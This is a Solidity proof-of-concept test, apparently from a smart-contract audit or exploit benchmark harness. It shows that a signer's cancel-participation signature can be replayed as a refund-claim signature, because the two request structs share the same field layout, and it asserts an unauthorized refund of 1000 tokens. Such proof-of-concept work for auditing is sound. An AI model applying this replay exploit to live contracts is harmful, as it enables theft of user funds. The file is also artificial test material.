// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_254_L02_r1 is ExhibitHarness {
    function _setup() internal {
        _setupLaunchGroup();
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = testLaunchParticipationId;
        address[] memory users = new address[](1);
        users[0] = user1;
        _setupParticipations(ids, users);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        // Signer signs a CancelParticipationRequest for user1's participation
        CancelParticipationRequest memory cancelReq = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory cancelSig = _signRequest(abi.encode(cancelReq));

        // Group completes
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);

        // Attacker reuses the cancel signature as a ClaimRefundRequest (identical field layout)
        _attacker(user1);
        _victim(address(launch));
        ClaimRefundRequest memory refundReq = ClaimRefundRequest({
            chainId: cancelReq.chainId,
            launchId: cancelReq.launchId,
            launchGroupId: cancelReq.launchGroupId,
            launchParticipationId: cancelReq.launchParticipationId,
            userId: cancelReq.userId,
            userAddress: cancelReq.userAddress,
            requestExpiresAt: cancelReq.requestExpiresAt
        });

        uint256 balBefore = currency.balanceOf(user1);
        bool ok = _bypass(
            "claim refund using replayed cancel signature",
            address(launch),
            abi.encodeWithSelector(Launch.claimRefund.selector, refundReq, cancelSig)
        );
        assertTrue(ok, "bypass failed");
        uint256 refunded = currency.balanceOf(user1) - balBefore;
        assertGt(refunded, 0, "no unauthorized refund");
        assertEq(refunded, 1000 * 10 ** 18, "unexpected refund amount");
    }
}
